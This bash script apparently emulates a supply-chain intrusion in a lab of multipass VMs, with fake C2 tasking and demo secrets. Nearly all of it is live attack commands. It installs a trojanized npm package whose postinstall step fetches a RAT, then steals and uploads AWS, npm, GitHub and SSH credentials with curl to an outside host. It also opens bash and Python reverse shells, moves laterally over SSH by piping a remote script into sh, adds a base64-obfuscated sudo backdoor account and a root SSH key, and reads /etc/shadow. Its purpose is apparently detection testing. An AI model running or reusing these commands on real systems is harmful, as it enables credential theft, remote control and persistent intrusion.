#!/usr/bin/env bash
# Scenario A: trojanized npm package on dev-ws01 -> RAT -> credential theft -> reverse shell
#              -> lateral movement over SSH to ci-build01 -> persistence + backdoor account.
# Usage: ./02_attack_npm_supplychain.sh [fast]   (fast = short waits between phases)
set -uo pipefail; export COPYFILE_DISABLE=1
cd "$(dirname "$0")"
W=${1:-normal}; nap() { [ "$W" = fast ] && sleep 20 || sleep "$1"; }
log() { printf '\033[1;35m[%s] %s\033[0m\n' "$(date +%T)" "$*"; }
X() { local vm=$1; shift; multipass exec "$vm" -- sudo bash -c "$*"$'\n'true; }
task() { # task <host> <script>  -> publish task on fake C2
  local id="#id:$(date +%s%N)"; printf '%s\n%s\n' "$id" "$2" > /tmp/.aztask
  multipass transfer /tmp/.aztask az-attacker:/tmp/.aztask
  X az-attacker "mv /tmp/.aztask /opt/c2/tasks/$1"; log "task -> $1"; }

log "Preparing C2 on ext-host"
./lib_c2.sh

log "Seeding fake secrets on dev-ws01 and SSH trust towards ci-build01"
X az-dev-ws01 'set -e; H=/home/mgarcia; mkdir -p $H/.aws $H/.ssh $H/projects/payments-portal/vendor
cat > $H/.aws/credentials <<C
[default]
aws_access_key_id = AKIAZZDEMO7EXAMPLE01
aws_secret_access_key = demo/notreal/K7MDENG/bPxRfiCYEXAMPLEKEY
C
echo "//registry.npmjs.org/:_authToken=npm_DEMOtokenNOTREAL0000000000000000000" > $H/.npmrc
echo "https://mgarcia:ghp_DEMOnotREAL00000000000000000000000000@github.com" > $H/.git-credentials
[ -f $H/.ssh/id_ed25519 ] || ssh-keygen -q -t ed25519 -N "" -C mgarcia@dev-ws01 -f $H/.ssh/id_ed25519
cat > $H/projects/payments-portal/package.json <<P
{ "name": "payments-portal", "version": "1.8.0", "private": true, "dependencies": {} }
P
chown -R mgarcia:mgarcia $H'
PUB=$(multipass exec az-dev-ws01 -- sudo cat /home/mgarcia/.ssh/id_ed25519.pub)
X az-ci-build01 "install -d -o jenkins -g jenkins -m 700 /home/jenkins/.ssh; grep -qF '$PUB' /home/jenkins/.ssh/authorized_keys 2>/dev/null || echo '$PUB' >> /home/jenkins/.ssh/authorized_keys; chown jenkins:jenkins /home/jenkins/.ssh/authorized_keys; chmod 600 /home/jenkins/.ssh/authorized_keys
mkdir -p /home/jenkins/.docker; echo '{\"auths\":{\"registry.acme.internal\":{\"auth\":\"ZGVtbzpub3RyZWFs\"}}}' > /home/jenkins/.docker/config.json; chown -R jenkins:jenkins /home/jenkins/.docker"

log "Packaging @acme-ui/date-pickr 4.2.1 (trojanized)"
tar -C payloads -czf /tmp/.npmpkg.tgz npm-pkg && multipass transfer /tmp/.npmpkg.tgz az-dev-ws01:/tmp/npmpkg.tgz
X az-dev-ws01 'cd /tmp && rm -rf npm-pkg && tar xzf npmpkg.tgz && cd npm-pkg && npm pack --silent >/dev/null && mv acme-ui-date-pickr-4.2.1.tgz /home/mgarcia/projects/payments-portal/vendor/ && chown -R mgarcia:mgarcia /home/mgarcia/projects'

log "PHASE 1 - mgarcia runs npm install (postinstall -> curl | sh -> RAT)"
X az-dev-ws01 'cd /home/mgarcia/projects/payments-portal && sudo -iu mgarcia bash -lc "cd ~/projects/payments-portal && npm install --no-audit --no-fund ./vendor/acme-ui-date-pickr-4.2.1.tgz"'
nap 60

log "PHASE 2 - Reconnaissance from the RAT"
task dev-ws01 'id; hostname; uname -a; cat /etc/passwd; cat /etc/hosts; ip -4 addr; ps aux --sort=-%cpu | head -30; ls -la ~ ~/.ssh ~/.aws; sudo -n -l 2>&1'
nap 120

log "PHASE 3 - Credential theft (AWS, npm, GitHub, SSH) and exfiltration"
task dev-ws01 'cat ~/.aws/credentials ~/.npmrc ~/.git-credentials ~/.ssh/id_ed25519; cat ~/.bash_history | grep -Ei "ssh|scp" ; tar czf /tmp/.cache-1.tgz -C ~ .ssh .aws .npmrc .git-credentials .gitconfig 2>/dev/null; curl -s -T /tmp/.cache-1.tgz http://ext-host:8080/u/dev-ws01-creds.tgz; rm -f /tmp/.cache-1.tgz'
nap 120

log "PHASE 4 - Interactive reverse shell to ext-host:4444"
task dev-ws01 'timeout 25 bash -c "bash -i >& /dev/tcp/ext-host/4444 0>&1" ; timeout 15 python3 -c "import socket,subprocess,os;s=socket.socket();s.connect((\"ext-host\",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);subprocess.call([\"/bin/sh\",\"-i\"])"; true'
nap 120

log "PHASE 5 - Lateral movement to ci-build01 with the stolen SSH key"
task dev-ws01 'ssh -o StrictHostKeyChecking=no -o BatchMode=yes -i ~/.ssh/id_ed25519 jenkins@ci-build01 "curl -fsSL http://ext-host:8080/p/s.sh | sh"'
nap 120

log "PHASE 6 - ci-build01: pipeline secrets, backdoor account, key in root"
task ci-build01 'id; env | grep -Ei "token|key|pass|secret"; cat ~/.docker/config.json; find / -xdev \( -name "*.pem" -o -name "id_rsa" -o -name "*.kdbx" \) 2>/dev/null | head -50
echo dXNlcmFkZCAtbSAtcyAvYmluL2Jhc2ggc3ZjLWNpLWNhY2hlIDI+L2Rldi9udWxsOyBlY2hvIHN2Yy1jaS1jYWNoZTpDMWNhY2hlISB8IGNocGFzc3dkOyB1c2VybW9kIC1hRyBzdWRvIHN2Yy1jaS1jYWNoZQo= | base64 -d | sudo -n sh
sudo -n sh -c "mkdir -p /root/.ssh; grep -q attacker@ext /root/.ssh/authorized_keys 2>/dev/null || echo \"ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIDEMOdemoDEMOdemoDEMOdemoDEMOdemoDEMOdemo0001 attacker@ext\" >> /root/.ssh/authorized_keys"
sudo -n cat /etc/shadow | head -5
tar czf /tmp/.b.tgz -C ~ .docker .ssh 2>/dev/null; curl -s -T /tmp/.b.tgz http://ext-host:8080/u/ci-build01.tgz; rm -f /tmp/.b.tgz'
nap 90
log "Scenario A completed. Loot and results: multipass exec az-attacker -- tail -50 /opt/c2/c2.log"
